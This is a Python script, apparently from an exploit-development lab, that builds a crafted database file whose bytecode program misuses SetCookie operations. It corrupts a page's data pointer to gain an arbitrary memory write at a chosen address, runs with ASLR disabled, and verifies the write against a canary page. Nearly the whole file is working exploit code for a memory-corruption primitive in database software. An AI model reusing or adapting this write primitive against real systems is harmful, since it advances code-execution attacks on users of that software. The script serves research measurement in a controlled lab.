#!/usr/bin/env python3
"""exp_general.py - general path when high32(aData) != high32(target)
(jop-endgame RAPPORT.md section 1.2, never measured before).

Principle (bin 1024; rel_aData = 1240 -> high32 field of MemPage.aData at M+1244):
  op0: SetCookie P1=2 P2=301 P3=bswap32(low32(M)+1208)  -> aData' = M+1208
  op1: SetCookie P1=2 P2=0   P3=bswap32(high32(T))     -> writes M+1244 (high32 field)
       => aData'' = high32(T)<<32 | (low32(M)+1208)
  op2: SetCookie P1=2 P2=p   P3=bswap32(w0)            -> writes aData''+36+4p
       p = ((low32(T) - low32(M) - 1244) mod 2^32) / 4  -> lands on T
  op3..: P2=p+1, p+2 ... contiguous dwords at T+4, T+8 ...

The payload depends on low32(M) = low32(aData), which is ASLR-random.  The lab
measurement therefore disables ASLR (setarch -R): aData becomes fixed and is
read from a first probe run.  Canary 2 is mapped at a DIFFERENT high32
(W80_CAN2_HI_DELTA=-1) and at low32 0x80001000.
"""
import os, re, sys
HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import gen_w80, lab

REL_A = 1240
REL_HI = REL_A + 4            # 1244
L2 = 0x80001000               # canary 2 low32 (set via W80_CAN2_LOW)
DELTA = -1
VALUES = [0xA1B2C3D4, 0xE5F60718, 0x293A4B5C, 0x6D7E8F90]


def bswap32(v):
    return int.from_bytes((v & 0xffffffff).to_bytes(4, 'big'), 'little')


def probe_aData():
    """probe run under setarch -R: aData of vacuum_db page 1 (deterministic)."""
    import mkprog
    pay = mkprog.make_payload([mkprog.op('Halt')])
    db = os.path.join(lab.WORK, 'gprobe.db')
    gen_w80.build_static(db, pay)
    p = lab.run(db, os.path.join(lab.WORK, 'ogprobe.db'), {'NB_SETCOOKIE': '1',
              'W80_CAN2_HI_DELTA': str(DELTA), 'W80_CAN2_LOW': '%x' % L2}, aslr_off=True)
    ads = set()
    for l in p.stderr.splitlines():
        m = re.search(r'NBSETCOOKIE iDb=2 idx=\d+ .* aData=(0x[0-9a-f]+)', l)
        if m:
            ads.add(int(m.group(1), 16))
    return ads


def main():
    ads = probe_aData()
    print('probe aData values (setarch -R):', [hex(a) for a in sorted(ads)])
    assert len(ads) == 1, ads
    M = ads.pop()
    L_M, H_M = M & 0xffffffff, M >> 32
    A = (L_M + REL_HI - 36) & 0xffffffff          # L_M + 1208
    H_T = H_M + DELTA
    T = (H_T << 32) | L2
    diff = L2 - (L_M + 1208)
    print('M=%#x L_M=%08x H_M=%04x ; T=%#x (H_T=%04x, L2=%08x)' % (M, L_M, H_M, T, H_T, L2))
    print('A = L_M+1208 = %08x ; diff L_T-(L_M+1208) = %d (allowed: [-2^31, 2^31)) -> %s' % (
        A, diff, 'OK' if -2**31 <= diff < 2**31 else 'OUT OF RANGE'))
    assert -2**31 <= diff < 2**31
    C = (L2 - L_M - REL_HI) & 0xffffffff
    assert C % 4 == 0, hex(C)
    p0 = C // 4
    print('p0 = %#x (%d)' % (p0, p0))
    ops = [
        gen_w80.OP('SetCookie', p1=2, p2=301, p3=bswap32(A)),
        gen_w80.OP('SetCookie', p1=2, p2=0, p3=bswap32(H_T)),
    ]
    for k, v in enumerate(VALUES):
        ops.append(gen_w80.OP('SetCookie', p1=2, p2=(p0 + k) & 0xffffffff, p3=bswap32(v)))
    ops.append(gen_w80.OP('Halt'))
    pay = gen_w80.mkprog.make_payload(ops)
    ok, est, out = gen_w80.check(pay)
    print('framing ok=%s est=%d' % (ok, est))
    assert ok
    db = os.path.join(lab.WORK, 'general.db')
    gen_w80.build_static(db, pay)
    p = lab.run(db, os.path.join(lab.WORK, 'ogeneral.db'),
                {'W80_DUMP': '1', 'NB_SETCOOKIE': '1', 'W80_CAN2_HI_DELTA': str(DELTA),
                 'W80_CAN2_LOW': '%x' % L2}, aslr_off=True)
    print(p.stdout.strip()[:140])
    lines = p.stderr.splitlines()
    for l in lines:
        if 'idx=301' in l or 'idx=302' in l or ('NBSETCOOKIE' in l and ('idx=%d ' % (p0 & 0x7fffffff) in l or 'idx=%d ' % p0 in l)):
            pass
    # show the SetCookie trace of the hijacked program (first 8 after the 1st pivot)
    idxs = []
    for l in lines:
        m = re.search(r'NBSETCOOKIE iDb=2 idx=(-?\d+) val=([0-9a-f]+) .* aData=(0x[0-9a-f]+)', l)
        if m:
            idxs.append((int(m.group(1)), m.group(2), int(m.group(3), 16)))
    start = next(i for i, x in enumerate(idxs) if x[0] == 301)
    for (ix, val, ad) in idxs[start:start + 2 + len(VALUES)]:
        print('  SetCookie idx=%-12d val=%s aData=%#x' % (ix, val, ad))
    pages = lab.parse_dump(p.stderr)
    got = pages.get('canary2')
    okw = False
    if got:
        # put4byte(P3=bswap32(v)) -> the memory dword is v (little-endian bytes)
        okw = all(got[4 * k:4 * k + 4] == v.to_bytes(4, 'little') for k, v in enumerate(VALUES))
        print('canary2 dump (0x00..0x1f):')
        print(lab.hexdump(got, 0, 0x20))
        other = [i for i in range(0, 0x100) if got[i] != 0xee and not (0 <= i < 4 * len(VALUES))]
        print('other changed bytes in canary2 first 0x100: %s' % (other[:8] or 'none'))
    print('GENERAL PATH (high32 different, 4 dwords = 16 bytes at %#x): %s' % (T, 'OK' if okw else 'FAIL'))
    print('segv=%s' % ('NBSEGV' in p.stderr))
    return 0 if okw else 1


if __name__ == '__main__':
    sys.exit(main())
